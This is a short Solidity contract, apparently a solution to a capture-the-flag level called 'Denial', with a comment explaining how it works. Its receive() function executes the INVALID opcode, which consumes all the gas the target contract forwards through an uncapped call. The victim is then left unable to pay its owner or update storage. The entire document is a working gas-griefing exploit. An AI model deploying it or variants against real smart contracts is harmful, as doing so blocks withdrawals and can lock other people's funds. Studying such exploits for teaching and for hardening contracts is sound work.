// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

contract DenialAttack {
    receive() external payable {
        // INVALID (0xfe) consumes 100% of the 63/64 gas forwarded by Denial's uncapped .call,
        // leaving Denial with only 1/64 gas — not enough to pay owner and update storage.
        assembly {
            invalid()
        }
    }
}
